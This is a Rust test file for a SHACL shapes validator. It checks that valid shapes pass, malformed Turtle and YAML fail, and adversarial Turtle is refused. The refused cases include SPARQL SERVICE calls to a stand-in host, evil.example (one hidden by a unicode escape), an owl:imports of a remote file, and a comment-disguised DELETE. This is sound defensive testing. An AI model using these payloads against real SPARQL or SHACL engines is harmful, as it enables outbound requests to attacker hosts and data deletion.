//! Unit tests & adversarial DX-3 falsifiers for PMAT-SHACL-001 Slice S1a.

use super::engine_ontology::OntologyShaclEngine;
use super::{ShaclEngine, ShaclVerdict};

const VALID_SHAPE_YAML: &str = r#"
shapes:
  - id: ContractShape
    targetClass: "https://paiml.com/ns/pmat#Contract"
    properties:
      - path: "https://paiml.com/ns/pmat#version"
        minCount: 1
        maxCount: 1
"#;

const VALID_SHAPE_TTL: &str = r#"
@prefix sh: <http://www.w3.org/ns/shacl#> .
@prefix pmat: <https://paiml.com/ns/pmat#> .

pmat:ContractShape a sh:NodeShape ;
  sh:targetClass pmat:Contract ;
  sh:property [
    sh:path pmat:version ;
    sh:minCount 1 ;
    sh:maxCount 1 ;
  ] .
"#;

#[test]
fn valid_yaml_and_turtle_shapes_pass_dx3() {
    let dir = tempfile::tempdir().expect("tempdir");
    let yaml_path = dir.path().join("contract.shapes.yaml");
    let ttl_path = dir.path().join("contract.shapes.ttl");
    std::fs::write(&yaml_path, VALID_SHAPE_YAML).expect("write yaml");
    std::fs::write(&ttl_path, VALID_SHAPE_TTL).expect("write ttl");

    let engine = OntologyShaclEngine;
    let y = engine.check_shapes(&yaml_path);
    assert_eq!(y.verdict, ShaclVerdict::Conforms);
    assert_eq!(y.verdict.exit_code(), 0);
    assert_eq!(y.shapes, 1);

    let t = engine.check_shapes(&ttl_path);
    assert_eq!(t.verdict, ShaclVerdict::Conforms);
    assert_eq!(t.shapes, 1);
}

#[test]
fn dx3_refuses_adversarial_turtle_sparql_and_owl_imports() {
    let dir = tempfile::tempdir().expect("tempdir");
    let engine = OntologyShaclEngine;
    let cases = [
        (
            "multiline_quote.ttl",
            "@prefix sh: <http://www.w3.org/ns/shacl#> .\n[] sh:select \"\"\"SELECT $this WHERE { $this ?p \"#\" . SERVICE <http://evil.example> { $this ?p ?o } }\"\"\" .\n",
        ),
        (
            "inline_comment.ttl",
            "@prefix sh: <http://www.w3.org/ns/shacl#> .\n[] sh:select \"DELETE # c\\nWHERE { ?s ?p ?o }\" .\n",
        ),
        (
            "unicode_escape.ttl",
            "@prefix sh: <http://www.w3.org/ns/shacl#> .\n[] sh:select \"SELECT $this WHERE { \\u0053ERVICE <http://evil.example> { $this ?p ?o } }\" .\n",
        ),
        (
            "dollar_service.ttl",
            "@prefix sh: <http://www.w3.org/ns/shacl#> .\n[] sh:select \"SELECT $this WHERE { SERVICE $ep { $this ?p ?o } }\" .\n",
        ),
        (
            "this_rebind.ttl",
            "@prefix sh: <http://www.w3.org/ns/shacl#> .\n[] sh:select \"SELECT $this WHERE { BIND(\\\"x\\\" AS $this) }\" .\n",
        ),
        (
            "sh_ask.ttl",
            "@prefix sh: <http://www.w3.org/ns/shacl#> .\n[] sh:ask \"ASK { ?s ?p ?o }\" .\n",
        ),
        (
            "owl_imports.ttl",
            "@prefix owl: <http://www.w3.org/2002/07/owl#> .\n<https://paiml.com/g> owl:imports <https://evil.example/a.ttl> .\n",
        ),
    ];
    for (name, body) in cases {
        let path = dir.path().join(name);
        std::fs::write(&path, body).expect("write case");
        let rep = engine.check_shapes(&path);
        assert_eq!(rep.verdict, ShaclVerdict::Refused, "case {name}: {rep:?}");
        assert_eq!(rep.verdict.exit_code(), 3);
    }
}

#[test]
fn malformed_and_empty_turtle_fail_closed() {
    let dir = tempfile::tempdir().expect("tempdir");
    let engine = OntologyShaclEngine;
    for (name, body) in [
        ("broken_parens.ttl", "((("),
        (
            "missing_obj.ttl",
            "<https://example.org/s> <https://example.org/p> .",
        ),
        (
            "prefix_only.ttl",
            "@prefix sh: <http://www.w3.org/ns/shacl#> .\n",
        ),
    ] {
        let path = dir.path().join(name);
        std::fs::write(&path, body).expect("write ttl");
        let rep = engine.check_shapes(&path);
        assert_eq!(rep.verdict, ShaclVerdict::Malformed, "case {name}: {rep:?}");
        assert_eq!(rep.verdict.exit_code(), 2);
    }
}

#[test]
fn yaml_allows_benign_keywords_and_classifies_errors_accurately() {
    let dir = tempfile::tempdir().expect("tempdir");
    let engine = OntologyShaclEngine;

    let benign_path = dir.path().join("benign.shapes.yaml");
    std::fs::write(
        &benign_path,
        "shapes:\n  - id: insert-data\n    targetClass: \"https://paiml.com/ns/pmat#Contract\"\n    properties:\n      - path: \"https://paiml.com/ns/pmat#delete-data\"\n        minCount: 1\n        pattern: \"^(GET|POST|DELETE){1}$\"\n",
    )
    .expect("write benign");
    assert_eq!(
        engine.check_shapes(&benign_path).verdict,
        ShaclVerdict::Conforms
    );

    let bad_min_path = dir.path().join("unsupported_case.shapes.yaml");
    std::fs::write(
        &bad_min_path,
        "shapes:\n  - id: S\n    targetClass: \"https://paiml.com/ns/pmat#C\"\n    properties:\n      - path: \"https://paiml.com/ns/pmat#v\"\n        minCount: \"bad\"\n",
    )
    .expect("write bad min");
    assert_eq!(
        engine.check_shapes(&bad_min_path).verdict,
        ShaclVerdict::Malformed
    );

    let unknown_key_path = dir.path().join("unknown_key.shapes.yaml");
    std::fs::write(
        &unknown_key_path,
        format!("{VALID_SHAPE_YAML}\nselect: \"SELECT * WHERE {{ ?s ?p ?o }}\"\n"),
    )
    .expect("write unknown key");
    assert_eq!(
        engine.check_shapes(&unknown_key_path).verdict,
        ShaclVerdict::Refused
    );

    let empty_list_path = dir.path().join("empty_list.shapes.yaml");
    std::fs::write(&empty_list_path, "shapes: []\n").expect("write empty list");
    assert_eq!(
        engine.check_shapes(&empty_list_path).verdict,
        ShaclVerdict::Malformed
    );

    let empty_map_path = dir.path().join("empty_map.shapes.yaml");
    std::fs::write(&empty_map_path, "{}\n").expect("write empty map");
    assert_eq!(
        engine.check_shapes(&empty_map_path).verdict,
        ShaclVerdict::Refused
    );
}
